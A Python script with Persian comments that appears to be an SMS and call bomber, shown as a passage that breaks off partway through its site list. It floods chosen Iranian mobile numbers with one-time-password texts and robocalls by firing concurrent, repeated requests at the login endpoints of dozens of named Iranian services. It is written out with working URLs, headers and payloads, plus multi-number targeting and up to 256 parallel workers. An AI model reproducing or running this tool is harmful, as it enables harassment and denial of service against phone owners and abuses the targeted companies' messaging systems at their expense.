#!/usr/bin/env python3
"""ارسال کد ورود یک‌بارمصرف (OTP) به شماره موبایل ایرانی: هم پیامک، هم تماس.

سایت‌ها: ۲۳۶ سایت ایرانی (دیجی‌کالا، اسنپ، ترب، شیپور، علی‌بابا، تپسی،
مخابرات من، گپ، نماوا، پاکلین، اکالا، اسنپ‌فود، جاباما، بهترینو، دیوار، لندو،
فیلم‌نت، بیمه‌بازار، زودکس، اسنپ مارکت، اسنپ دکتر، هوال وکیل، باما، فیدیبو، شب،
اتاقک، طاقچه، خانومی، ژاکت، کتاب‌راه، موبیت، سیب‌بانک، الوپیک سفیر، دیجی‌پی،
تپسی رانندگان، اسنپ دیجیتال، اسنپ‌شاپ، شاد، روبیکا، تلوبیون، تترلند، تیمچه،
ویرگول، دیجی‌فای، کشف‌شده‌های تازه و ...).

هر سایت می‌تواند کانال «پیامک» و/یا «تماس» داشته باشد؛ هر کدام جدا شمرده
و جدا در گزارش نوشته می‌شود. بعضی سایت‌ها چند مرحله‌ای‌اند (گرفتن توکن از صفحه
و بعد ارسال کد) که در قالب seq تعریف شده‌اند؛ مثلا کتاب‌راه اول توکن‌های
__VIEWSTATE را از فرم ورود می‌گیرد و بعد شماره را می‌فرستد.

سایت‌هایی که کپچای اجباری دارند (مثل بانیمود، وندر، دیجی‌پی، صافرمارکت،
لیمومی، بادپاراک، بهرام‌شاپ، درنکست، اسنپ‌شاپ) عمداً گذاشته نشده‌اند چون
کپچا باعث خرابی خودکار می‌شود؛ سایت‌های تازه‌تر از لیست به‌روز Charon-SMS-Bomber
گرفته شده‌اند و اگر آدرسی عوض شود، اسکریپت خودکار سراغ لیست آنلاین می‌رود.

در دورهای بعدی، سایت‌ها از خود سایت‌ها ( صفحهٔ ورود و فایل‌های JS) و
ریپازیتوری‌های دیگر (promoxy، BomberPlus و ...) پیدا و یک‌به‌یک با شمارهٔ تست
۰۹۱۲۳۴۵۷۸۶ زنده امتحان شدند؛ این‌ها جواب ۲xx با «کد ارسال شد» دادند و اضافه
شدند: سیبچه، ای‌استخدام، مدیسه، سروش، اقامت۲۴، افق کوروش، باسلام، فلای‌تودی،
لست‌سکند، زرین‌پال، نکست‌پی، مکتب‌خونه، درمانکده، بینو، فرادرس، ایران هتل آنلاین.
بقیهٔ کاندیداها (بیش از ۱۵۰ مورد) ۴۰۴/۴۰۳، کپچا، خطای DNS یا پاسخ HTML بی‌پیام
دادند و گذاشته نشدند.

از ریپازیتوری mehdi4430/mehdi نیز ۳۵ سایت/درخواست تازه درآمد و زنده تست شد:
بیمه‌لند، بیمه پارسیان، ای‌بیمه‌نامه، آی‌بیمه، ازکی‌وام، ارزونکس، آل دیجیتال،
اکتیو کلینرز، تو ایکس، دشوز، سرمایه‌کس، ریحا، رهینو، ام‌پی‌فینکس، موتور برق،
مسترکالا، کارنامه، پلازا، مال‌تینا، سالام‌بابا، جانبی، سراد، کترینگ، بیمه، پد میرا،
کارت سبز، عطاری علی‌بابا، قشم‌مینورا، لوکسیرانا، شیوا، وکیل‌جو، دکترساینا، نوبت،
سیب‌اپ و دکترتو. کانال «تماس» هم برای ترب، دیجی‌کالا، جاباما و بیمه‌بازار
اضافه شد (الان ۷ سایت تماس دارند: مخابرات من، گپ، تپسی، ترب، دیجی‌کالا، جاباما، بیمه‌بازار).

اجرا:
    python otp_sender.py                # تعاملی
    python otp_sender.py 09121234567     # شماره به عنوان آرگومان
    python otp_sender.py +989121234567 2 1   # شماره، تعداد، فاصله (ثانیه)
    python otp_sender.py 09121234567-09351234567   # چند شماره با خط تیره
    python otp_sender.py 09121234567,09351234567 2 1   # چند شماره + تعداد + فاصله

چند شماره را می‌شود با «-» یا کاما یا فاصله (و در ورودی تعاملی با خط جدید) داد؛
برای هر شماره جداگانه و پشت سر هم ارسال و گزارش می‌شود.

ارسال هم‌زمان است: همهٔ سایت‌ها و کانال‌ها با هم و در چند نخ فرستاده می‌شوند
(تا MAX_WORKERS=256 درخواست در یک لحظه؛ با متغیر محیطی OTP_WORKERS قابل تغییر است،
مثلاً OTP_WORKERS=512). عددی که برای «فاصله» می‌دهید فاصلهٔ تکرار همان سایت است، پس
با فاصلهٔ ۱ ثانیه همهٔ APIها هم‌زمان پیام می‌فرستند و هر ثانیه یک بار تکرار می‌شود.
هر نخ اتصال HTTPS خود را باز نگه می‌دارد (keep-alive) تا هندشیک TLS تکرار نشود و
تایم‌اوت هر درخواست ۴ ثانیه برای اتصال و ۱۰ ثانیه برای پاسخ است.

اگر آدرس یا شکل درخواست یکی از سایت‌ها عوض شود، اسکریپت خودکار سراغ
آدرس‌های جایگزین همان سایت (و در نهایت لیست آنلاین) می‌رود.
"""

import json
import os
import random
import re
import sys
import threading
import time
import uuid
from pathlib import Path

import requests
from requests.adapters import HTTPAdapter

# ---------- رنگ‌ها و ظاهر ----------

RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"
CYAN = "\033[96m"
MAGENTA = "\033[95m"
GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
BLUE = "\033[94m"

BANNER = r"""
        .------------.
       /              \
      |   (o)    (o)   |
      |                |
      |      /  \      |
       \    ( __ )    /
        '------------'
       __||________||__
      /__||________||__\
         ||        ||
        /  \      /  \
"""

SIGNATURE = "Arbab-BaBi"

UA = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
)

DEVICE_ID = "otp-sender-9f1c4f7a-2d3e-4b8a-9c5d-6e7f8a9b0c1d"

DEFAULT_HEADERS = {
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "fa-IR,fa;q=0.9,en;q=0.8",
    "User-Agent": UA,
}

CHANNELS = ("sms", "call", "telegram", "whatsapp")
CHANNEL_LABEL = {
    "sms": "پیامک ارسال شد",
    "call": "تماس گرفته شد",
    "telegram": "کد در تلگرام ارسال شد",
    "whatsapp": "کد در واتساپ ارسال شد",
}
CHANNEL_FAIL = {
    "sms": "پیامک ارسال نشد",
    "call": "تماس گرفته نشد",
    "telegram": "کد تلگرام ارسال نشد",
    "whatsapp": "کد واتساپ ارسال نشد",
}
CHANNEL_TITLE = {
    "sms": "پیامک",
    "call": "تماس",
    "telegram": "تلگرام",
    "whatsapp": "واتساپ",
}

MAX_WORKERS = int(os.environ.get("OTP_WORKERS", "256") or 256)


def show_banner() -> None:
    print()
    for i, line in enumerate(BANNER.strip("\n").splitlines()):
        color = CYAN if i % 2 == 0 else MAGENTA
        print(f"{BOLD}{color}{line}{RESET}")
    print(f"{BOLD}{CYAN}              {SIGNATURE}{RESET}")
    print(f"{DIM}  ────────────────────────────────────────{RESET}\n")


def say(text: str, color: str = "") -> None:
    print(f"{color}{text}{RESET}")


# ---------- نرمال‌سازی شماره ----------

DIGIT_MAP = str.maketrans("۰۱۲۳۴۵۶۷۸۹٠١٢٣٤٥٦٧٨٩", "01234567890123456789")


def normalize_phone(raw: str) -> str:
    """هر شکلی از شماره را به 09xxxxxxxxx تبدیل می‌کند."""
    digits = re.sub(r"\D", "", raw.translate(DIGIT_MAP))
    if digits.startswith("0098"):
        digits = digits[4:]
    elif digits.startswith("98") and len(digits) >= 12:
        digits = digits[2:]
    digits = digits.lstrip("0")
    if len(digits) != 10 or not digits.startswith("9"):
        raise ValueError("شماره موبایل معتبر نیست (نمونه: 09121234567)")
    return "0" + digits


def split_phones(raw: str) -> list:
    """چند شماره را با خط تیره، کاما، فاصله یا خط جدید جدا می‌کند."""
    tokens = [
        t for t in re.split(r"[-–—,;،\s]+", raw.translate(DIGIT_MAP)) if t
    ]
    parts, buffer = [], ""
    for token in tokens:
        candidate = buffer + token
        if len(re.sub(r"\D", "", candidate)) >= 10:
            parts.append(candidate)
            buffer = ""
        else:
            buffer = candidate
    if buffer:
        parts.append(buffer)
    if not parts:
        raise ValueError("شماره موبایل معتبر نیست (نمونه: 09121234567)")
    phones = []
    for part in parts:
        phone = normalize_phone(part)
        if phone not in phones:
            phones.append(phone)
    return phones


# ---------- تعریف سایت‌ها ----------
# هر سایت دو بخش دارد: sms و call (هر کدام لیستی از درخواست‌ها).
# درخواست‌های هر کانال به ترتیب امتحان می‌شوند؛ اولی که جواب داد دفعهٔ بعد
# اول امتحان می‌شود.
#
# جای‌نماها در url / payload / data / params جایگزین می‌شوند:
#   {local} → 09123456789      {cc} → 9123456789      {intl} → +989123456789

JSON = {"Content-Type": "application/json"}
FORM = {"Content-Type": "application/x-www-form-urlencoded"}


def req(method, url, headers=None, **kw):
    return {"method": method, "url": url, "headers": headers or {}, **kw}


SITES = [
    {
        "id": "digikala",
        "name": "دیجی‌کالا",
        "remote": "Digikala",
        "sms": [
            req("POST", "https://api.digikala.com/v1/user/authenticate/",
                {**JSON, "Origin": "https://www.digikala.com",
                 "Referer": "https://www.digikala.com/"},
                payload={"backurl": "/", "username": "{local}", "otp_call": False}),
        ],
        "call": [
            req("POST", "https://api.digikala.com/v1/user/authenticate/",
                {**JSON, "Origin": "https://www.digikala.com",
                 "Referer": "https://www.digikala.com/"},
                payload={"backurl": "/", "username": "{local}", "otp_call": True}),
        ],
    },
    {
        "id": "snapp",
        "name": "اسنپ",
        "remote": "Snapp",
        "sms": [
            req("POST", "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp",
                {**JSON, "Origin": "https://app.snapp.taxi",
                 "Referer": "https://app.snapp.taxi/"},
                payload={"cellphone": "{local}"}),
            req("POST", "https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp",
                {**JSON, "Origin": "https://app.snapp.taxi",
                 "Referer": "https://app.snapp.taxi/"},
                payload={"cellphone": "{local}", "extra_methods": ["sms"],
                         "attestation": ""}),
        ],
        "call": [],
    },
    {
        "id": "torob",
        "name": "ترب",
        "remote": "Torob",
        "sms": [
            req("GET", "https://api.torob.com/a/phone/send-pin/",
                {"Referer": "https://torob.com/"},
                params={"phone_number": "{local}"}),
        ],
        "call": [
            req("GET", "https://api.torob.com/v4/user/phone/send-voice-otp/",
                {"Referer": "https://www.torob.com/"},
                params={"phone_number": "{local}", "source": "next_mobile",
                        "_landing_page": "user_profile"}),
        ],
    },
    {
        "id": "sheypoor",
        "name": "شیپور",
        "remote": "Sheypoor",
        "sms": [
            req("POST", "https://www.sheypoor.com/api/v10.0.0/auth/send",
                {**JSON, "Origin": "https://www.sheypoor.com",
                 "Referer": "https://www.sheypoor.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "alibaba",
        "name": "علی‌بابا",
        "remote": "AliBaba",
        "sms": [
            req("POST", "https://ws.alibaba.ir/api/v3/account/mobile/otp",
                {**JSON, "Origin": "https://www.alibaba.ir"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "tapsi",
        "name": "تپسی",
        "remote": "Tap30",
        "sms": [
            req("POST", "https://tap33.me/api/v2/user",
                {**JSON, "Origin": "https://tap30.ir", "Referer": "https://tap30.ir/"},
                payload={"credential": {"phoneNumber": "{local}",
                                        "role": "PASSENGER"}}),
            req("POST", "https://api.tapsi.ir/api/v2.2/user",
                {**JSON, "Origin": "https://tapsi.ir", "Referer": "https://tapsi.ir/"},
                payload={"credential": {"phoneNumber": "{local}",
                                        "role": "PASSENGER"},
                         "otpOption": "SMS"}),
            req("POST", "https://tap33.me/api/v2/user",
                {**JSON, "Origin": "https://app.tapsi.cab",
                 "Referer": "https://app.tapsi.cab/"},
                payload={"credential": {"phoneNumber": "{local}",
                                        "role": "BIKER"}}),
        ],
        "call": [
            req("POST", "https://api.tapsi.ir/api/v2.2/user",
                {**JSON, "Origin": "https://tapsi.ir", "Referer": "https://tapsi.ir/"},
                payload={"credential": {"phoneNumber": "{local}",
                                        "role": "PASSENGER"},
                         "otpOption": "ROBO_CALL"}),
        ],
    },
    {
        "id": "tci",
        "name": "مخابرات من",
        "remote": "TCI",
        "cooldown": 125,
        "sms": [
            req("POST", "https://my.tci.ir/api/v1/otp/send/sms",
                {**JSON, "X-Device-ID": DEVICE_ID, "Origin": "https://my.tci.ir",
                 "Referer": "https://my.tci.ir/"},
                payload={"recipient_number": "{local}", "method": "sms"}),
        ],
        "call": [
            req("POST", "https://my.tci.ir/api/v1/otp/send/sms",
                {**JSON, "X-Device-ID": DEVICE_ID, "Origin": "https://my.tci.ir",
                 "Referer": "https://my.tci.ir/"},
                payload={"recipient_number": "{local}", "method": "voice"}),
        ],
    },
    {
        "id": "gap",
        "name": "گپ",
        "remote": "Gap",
        "sms": [
            req("GET", "https://core.gap.im/v1/user/add.json",
                params={"mobile": "{intl}"}),
        ],
        "call": [
            req("GET", "https://core.gap.im/v1/user/resendCode.json",
                params={"mobile": "{intl}", "type": "IVR"}),
        ],
    },
    {
        "id": "paklean",
        "name": "پاکلین",
        "remote": "Paklean",
        "sms": [
            req("POST", "https://client.api.paklean.com/user/resendCode",
                {**JSON, "Origin": "https://paklean.com"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "namava",
        "name": "نماوا",
        "remote": "Namava",
        "sms": [
            req("POST", "https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request",
                {**JSON, "Origin": "https://www.namava.ir"},
                payload={"UserName": "{intl}"}),
        ],
        "call": [],
    },
    {
        "id": "okala",
        "name": "اکالا",
        "remote": "Okala",
        "sms": [
            req("POST",
                "https://apigateway.okala.com/api/voyager/C/CustomerAccount/OTPRegister",
                {**JSON, "Origin": "https://www.okala.com",
                 "Referer": "https://www.okala.com/auth"},
                payload={"mobile": "{local}", "deviceTypeCode": 7,
                         "confirmTerms": True, "notRobot": False,
                         "otpType": 0, "ValidationCodeCreateReason": 5,
                         "OtpApp": 0, "IsAppOnly": False}),
        ],
        "call": [],
    },
    {
        "id": "snappfood",
        "name": "اسنپ‌فود",
        "remote": "SnappFood",
        "sms": [
            req("POST", "https://user.snappfood.ir/v1/auth/otp/send",
                {**JSON, "Origin": "https://snappfood.ir",
                 "Referer": "https://snappfood.ir/login/phone/"},
                payload={"mobile_number": "{local}", "type": "Customer"}),
        ],
        "call": [],
    },
    {
        "id": "jabama",
        "name": "جاباما",
        "remote": "Jabama",
        "sms": [
            req("POST", "https://taraazws.jabama.com/api/v4/account/send-code",
                {**JSON, "Origin": "https://jabama.com",
                 "Referer": "https://jabama.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [
            req("POST", "https://gw.jabama.com/api/taraaz/v1/user/auth"
                "/speak-otp/{local}",
                {"Accept": "application/json",
                 "Origin": "https://jabama.com",
                 "Referer": "https://jabama.com/auth"}),
        ],
    },
    {
        "id": "behtarino",
        "name": "بهترینو",
        "remote": "Behtarino",
        "sms": [
            req("POST", "https://bck.behtarino.com/api/v1/users/jwt_phone_verification/",
                {**JSON, "Origin": "https://behtarino.com",
                 "Referer": "https://behtarino.com/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "snapp_express",
        "name": "اسنپ اکسپرس",
        "remote": "Snapp Express",
        "sms": [
            req("POST",
                "https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass",
                {**FORM, "Origin": "https://snapp.express",
                 "Referer": "https://snapp.express/"},
                data={"cellphone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "digikalajet",
        "name": "دیجی‌کالا جت",
        "remote": "Digikala Jet",
        "sms": [
            req("POST", "https://api.digikalajet.ir/user/login-register/",
                {**JSON, "Origin": "https://digikalajet.ir",
                 "Referer": "https://digikalajet.ir/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "achareh",
        "name": "آچاره",
        "remote": "Achareh",
        "sms": [
            req("POST", "https://api.achareh.co/v2/accounts/login/",
                {**JSON, "Origin": "https://achareh.co",
                 "Referer": "https://achareh.co/"},
                payload={"phone": "98{cc}"}),
        ],
        "call": [],
    },
    {
        "id": "komodaa",
        "name": "کمدا",
        "remote": "Komodaa",
        "sms": [
            req("POST", "https://api.komodaa.com/api/v2.6/loginRC/request",
                {**JSON, "Origin": "https://komodaa.com",
                 "Referer": "https://komodaa.com/"},
                payload={"phone_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "chechilas",
        "name": "چچیلاس",
        "remote": "Chechilas",
        "sms": [
            req("POST", "https://chechilas.com/user/login",
                {**FORM, "Origin": "https://chechilas.com",
                 "Referer": "https://chechilas.com/"},
                data={"mob": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "abantether",
        "name": "آبان‌تتر",
        "remote": "AbanTether",
        "sms": [
            {
                "seq": [
                    req("POST", "https://api.abantether.ir/api/v3/auths/login",
                        {**JSON, "Origin": "https://abantether.com",
                         "Referer": "https://abantether.com/"},
                        payload={"phone_number": "{local}"}),
                    req("POST", "https://api.abantether.ir/api/v1/auths/login/phone/send",
                        {**JSON, "Origin": "https://abantether.com",
                         "Referer": "https://abantether.com/"},
                        payload={}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "lendo",
        "name": "لندو",
        "remote": "Lendo",
        "sms": [
            req("POST", "https://api.lendo.ir/api/customer/auth/send-otp",
                {**JSON, "Origin": "https://lendo.ir",
                 "Referer": "https://lendo.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "filmnet",
        "name": "فیلم‌نت",
        "remote": "FilmNet",
        "sms": [
            req("GET", "https://api-v2.filmnet.ir/access-token/users/{ir}/otp",
                {"Accept": "application/json", "Origin": "https://filmnet.ir",
                 "Referer": "https://filmnet.ir/"}),
        ],
        "call": [],
    },
    {
        "id": "bimebazar",
        "name": "بیمه‌بازار",
        "remote": "Bimebazar",
        "sms": [
            req("POST", "https://bimebazar.com/accounts/api/login_sec/",
                {**JSON, "Origin": "https://bimebazar.com",
                 "Referer": "https://bimebazar.com/"},
                payload={"username": "{local}", "type": "otp"}),
            req("POST", "https://bimebazar.com/api/ums/auth/v1/otp/create",
                {**JSON, "Origin": "https://bimebazar.com",
                 "Referer": "https://bimebazar.com/"},
                payload={"phone_number": "{local}"}),
        ],
        "call": [
            req("POST", "https://bimebazar.com/api/ums/auth/v1/otp/create",
                {**JSON, "Origin": "https://bimebazar.com",
                 "Referer": "https://bimebazar.com/"},
                payload={"phone_number": "{local}", "method": "call"}),
        ],
    },
    {
        "id": "zoodex",
        "name": "زودکس",
        "remote": "Zoodex",
        "sms": [
            req("POST", "https://admin.zoodex.ir/api/v1/login/check",
                {**JSON, "Origin": "https://zoodex.ir",
                 "Referer": "https://zoodex.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "snapp_market",
        "name": "اسنپ مارکت",
        "remote": "Snapp Market",
        "sms": [
            req("POST",
                "https://svc.snapp.market/mobile/v4/user/loginMobileWithNoPass"
                "?client=PWA&deviceType=PWA",
                {**FORM, "Origin": "https://snapp.market",
                 "Referer": "https://snapp.market/"},
                data={"captcha": "", "cellphone": "{local}",
                      "optionalLoginToken": "true"}),
        ],
        "call": [],
    },
    {
        "id": "divar",
        "name": "دیوار",
        "remote": "Divar",
        "sms": [
            req("POST", "https://api.divar.ir/v8/auth/open-initiate-page",
                {**JSON, "Origin": "https://divar.ir",
                 "Referer": "https://divar.ir/"},
                payload={
                    "specification": {
                        "page": 1,
                        "data": {
                            "data": {
                                "phone": {"str": {"value": "{local}"}},
                                "send_code_method": {"str": {"value": "SMS"}},
                            },
                            "online_request_response_data": {},
                        },
                        "is_reload": False,
                    }
                }),
        ],
        "call": [],
    },
    {
        "id": "snapp_doctor",
        "name": "اسنپ دکتر",
        "remote": "Snapp Doctor",
        "sms": [
            req("GET", "https://api.snapp.doctor/userauth/otp",
                {"Accept": "application/json", "Origin": "https://snapp.doctor",
                 "Referer": "https://snapp.doctor/login/"},
                params={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "shahrfarsh",
        "name": "شهر فرش",
        "remote": "ShahrFarsh",
        "sms": [
            req("POST", "https://shahrfarsh.com/Account/Login",
                {**FORM, "Origin": "https://shahrfarsh.com",
                 "Referer": "https://shahrfarsh.com/Account/Login"},
                data={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "hovalvakil",
        "name": "هوال وکیل",
        "remote": "HovalVakil",
        "sms": [
            req("GET", "https://api.hovalvakil.com/api/User/SendConfirmCode",
                {"Accept": "application/json", "Origin": "https://hovalvakil.com",
                 "Referer": "https://hovalvakil.com/"},
                params={"userName": "{cc}"}),
        ],
        "call": [],
    },
    {
        "id": "snapp_digital",
        "name": "اسنپ دیجیتال",
        "remote": "Snapp Digital",
        "sms": [
            req("POST",
                "https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp",
                {**JSON, "Origin": "https://digitalsignup.snapp.ir",
                 "Referer": "https://digitalsignup.snapp.ir/"},
                payload={"cellphone": "{local}", "attestation_method": "sms"}),
        ],
        "call": [],
    },
    {
        "id": "tapsi_drivers",
        "name": "تپسی رانندگان",
        "remote": "Tapsi Drivers",
        "sms": [
            req("POST", "https://api.tapsi.ir/api/v2.2/user",
                {**JSON, "Origin": "https://tapsi.ir",
                 "Referer": "https://tapsi.ir/"},
                payload={"credential": {"phoneNumber": "{local}",
                                        "role": "DRIVER"},
                         "otpOption": "SMS"}),
        ],
        "call": [],
    },
    {
        "id": "bama",
        "name": "باما",
        "remote": "Bama",
        "sms": [
            req("POST", "https://account.bama.ir/api/otp/generate/v4",
                {**FORM, "Accept": "application/json", "x-client-os": "ios",
                 "x-market-name": "Web_Mobile", "x-user-context": "{uuid}",
                 "Origin": "https://bama.ir",
                 "Referer": "https://bama.ir/login"},
                data={"username": "{local}", "client_id": "popuplogin"}),
        ],
        "call": [],
    },
    {
        "id": "fidibo",
        "name": "فیدیبو",
        "remote": "Fidibo",
        "sms": [
            req("POST", "https://api.fidibo.com/identity/login/prepare",
                {**JSON, "Origin": "https://fidibo.com",
                 "Referer": "https://fidibo.com/login"},
                payload={"username": "98-{cc}"}),
        ],
        "call": [],
    },
    {
        "id": "shab",
        "name": "شب",
        "remote": "Shab",
        "sms": [
            req("POST", "https://api.shab.ir/api/fa/sandbox/v_1_4/auth/login-otp",
                {**JSON, "Origin": "https://www.shab.ir",
                 "Referer": "https://www.shab.ir/login"},
                payload={"mobile": "{local}", "country_code": "+98"}),
        ],
        "call": [],
    },
    {
        "id": "hamrah_mechanic",
        "name": "همراه مکانیک",
        "remote": "HamrahMechanic",
        "sms": [
            req("POST", "https://www.hamrah-mechanic.com/api/v1/membership/otp",
                {**JSON, "Origin": "https://www.hamrah-mechanic.com",
                 "Referer": "https://www.hamrah-mechanic.com/membersignin/"},
                payload={
                    "PhoneNumber": "{local}",
                    "prevDomainUrl": None,
                    "landingPageUrl":
                        "https://www.hamrah-mechanic.com/membersignin/",
                    "orderPageUrl":
                        "https://www.hamrah-mechanic.com/membersignin/",
                    "prevUrl": None,
                    "referrer": None,
                }),
        ],
        "call": [],
    },
    {
        "id": "otaghak",
        "name": "اتاقک",
        "remote": "Otaghak",
        "sms": [
            {
                "seq": [
                    req("POST",
                        "https://core.otaghak.com/odata/Otaghak/Users/UserExists",
                        {**JSON, "Origin": "https://otaghak.com",
                         "Referer": "https://otaghak.com/login/"},
                        payload={"username": "{local}"}),
                    req("POST",
                        "https://core.otaghak.com/odata/Otaghak/Users/"
                        "SendVerificationCode",
                        {**JSON, "Origin": "https://otaghak.com",
                         "Referer": "https://otaghak.com/login/"},
                        payload={"username": "{local}", "isShortOtp": True}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "taaghche",
        "name": "طاقچه",
        "remote": "Taaghche",
        "sms": [
            req("POST",
                "https://gw.taaghche.com/v4/site/auth/login",
                {**JSON, "Origin": "https://taaghche.com",
                 "Referer": "https://taaghche.com/login"},
                payload={"contact": "{local}", "forceOtp": False}),
        ],
        "call": [],
    },
    {
        "id": "khanoumi",
        "name": "خانومی",
        "remote": "Khanoumi",
        "sms": [
            req("POST",
                "https://accounts.khanoumi.com/api/nim/v1/account/login/init",
                {**FORM, "Origin": "https://accounts.khanoumi.com",
                 "Referer": "https://accounts.khanoumi.com/"},
                data={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "zhaket",
        "name": "ژاکت",
        "remote": "Zhaket",
        "sms": [
            {
                "seq": [
                    req("POST", "https://api.zhaket.com/v2/auth/start",
                        {**JSON, "Origin": "https://www.zhaket.com",
                         "Referer": "https://www.zhaket.com/login"},
                        payload={"username": "{local}"}),
                    req("POST", "https://api.zhaket.com/v2/auth/send-code",
                        {**JSON, "Origin": "https://www.zhaket.com",
                         "Referer": "https://www.zhaket.com/login"},
                        payload={"username": "{local}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "dastaneman",
        "name": "داستان‌مان",
        "remote": "Dastaneman",
        "sms": [
            req("POST", "https://dastaneman.com/User/SendCode",
                {**FORM, "Origin": "https://dastaneman.com",
                 "Referer": "https://dastaneman.com/"},
                data={"mobile": "0098{cc}"}),
        ],
        "call": [],
    },
    {
        "id": "digistyle",
        "name": "دیجی‌استایل",
        "remote": "DigiStyle",
        "sms": [
            req("POST", "https://api.digikala.com/v1/user/authenticate/",
                {**JSON, "Origin": "https://www.digikala.com",
                 "Referer": "https://www.digikala.com/"},
                payload={"backurl": "/", "username": "{local}",
                         "otp_call": False}),
        ],
        "call": [],
    },
    {
        "id": "mobit",
        "name": "موبیت",
        "remote": "Mobit",
        "sms": [
            req("POST", "https://api.mobit.ir/api/web/v8/register/register",
                {**JSON, "Origin": "https://mobit.ir",
                 "Referer": "https://mobit.ir/"},
                payload={"number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "alopeyk_safir",
        "name": "الوپیک سفیر",
        "remote": "Alopeyk Safir",
        "sms": [
            req("POST", "https://api.alopeyk.com/safir-service/api/v1/login",
                {**JSON, "Origin": "https://alopeyk.com",
                 "Referer": "https://alopeyk.com/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "ketabrah",
        "name": "کتاب‌راه",
        "remote": "Ketabrah",
        "sms": [
            {
                "seq": [
                    req("GET", "https://ketabrah.com/users/signin",
                        {"Accept": "text/html"},
                        extract={
                            "vs": 're:name="__VIEWSTATE"[^>]*value="([^"]+)"',
                            "vsg": 're:name="__VIEWSTATEGENERATOR"'
                                   '[^>]*value="([^"]+)"',
                            "ev": 're:name="__EVENTVALIDATION"'
                                  '[^>]*value="([^"]+)"',
                        }),
                    req("POST", "https://ketabrah.com/users/signin",
                        {**FORM, "Origin": "https://ketabrah.com",
                         "Referer": "https://ketabrah.com/users/signin"},
                        data={
                            "__VIEWSTATE": "{vs}",
                            "__VIEWSTATEGENERATOR": "{vsg}",
                            "__EVENTVALIDATION": "{ev}",
                            "ucSignin$email": "{local}",
                            "ucSignin$btnSigninOrSignup": "ورود به کتاب‌راه",
                        }),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "sibbank",
        "name": "سیب بانک",
        "remote": "SibBank",
        "sms": [
            req("POST", "https://api.sibbank.ir/v1/auth/login",
                {**JSON, "Origin": "https://sibbank.ir",
                 "Referer": "https://sibbank.ir/"},
                payload={"phone_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "gapfilm",
        "name": "گپ فیلم",
        "remote": "GapFilm",
        "sms": [
            req("POST", "https://core.gapfilm.ir/api/v3.1/Account/Login",
                {**JSON, "Origin": "https://gapfilm.ir",
                 "Referer": "https://gapfilm.ir/"},
                payload={"Type": 3, "Username": "{intl}",
                         "SourceChannel": "GF_WebSite"}),
        ],
        "call": [],
    },
    {
        "id": "bit24",
        "name": "بیت۲۴",
        "remote": "Bit24",
        "sms": [
            req("POST", "https://bit24.cash/auth/bit24/api/v3/auth/check-mobile",
                {**JSON, "Origin": "https://bit24.cash",
                 "Referer": "https://bit24.cash/"},
                payload={"mobile": "{local}", "contry_code": "98"}),
        ],
        "call": [],
    },
    {
        "id": "ghabzino",
        "name": "قبضینو",
        "remote": "Ghabzino",
        "sms": [
            req("POST",
                "https://application2.billingsystem.ayantech.ir/WebServices/"
                "Core.svc/requestActivationCode",
                {**JSON, "Origin": "https://ghabzino.ir",
                 "Referer": "https://ghabzino.ir/"},
                payload={"Parameters": {"ApplicationType": "Web",
                                         "MobileNumber": "{local}"}}),
        ],
        "call": [],
    },
    {
        "id": "barghman",
        "name": "برق من",
        "remote": "Bargh-e Man",
        "sms": [
            req("POST", "https://uiapi2.saapa.ir/api/otp/sendCode",
                {**JSON, "Origin": "https://barghman.ir",
                 "Referer": "https://barghman.ir/"},
                payload={"mobile": "{local}", "from_meter_buy": False}),
        ],
        "call": [],
    },
    {
        "id": "tetherland",
        "name": "تترلند",
        "remote": "Tetherland",
        "sms": [
            req("POST", "https://service.tetherland.com/api/v5/login-register",
                {**JSON, "Origin": "https://tetherland.com",
                 "Referer": "https://tetherland.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "classino",
        "name": "کلاسینو",
        "remote": "Classino",
        "sms": [
            req("POST", "https://student.classino.com/otp/v1/api/login",
                {**JSON, "Origin": "https://classino.com",
                 "Referer": "https://classino.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "beroozmart",
        "name": "بروزمارت",
        "remote": "Beroozmarket",
        "sms": [
            req("POST", "https://api.beroozmart.com/api/pub/account/send-otp",
                {**JSON, "Origin": "https://beroozmart.com",
                 "Referer": "https://beroozmart.com/"},
                payload={"mobile": "{local}", "sendViaSms": True}),
        ],
        "call": [],
    },
    {
        "id": "pinket",
        "name": "پینکت",
        "remote": "Pinket",
        "sms": [
            req("POST", "https://pinket.com/api/cu/v2/phone-verification",
                {**JSON, "Origin": "https://pinket.com",
                 "Referer": "https://pinket.com/"},
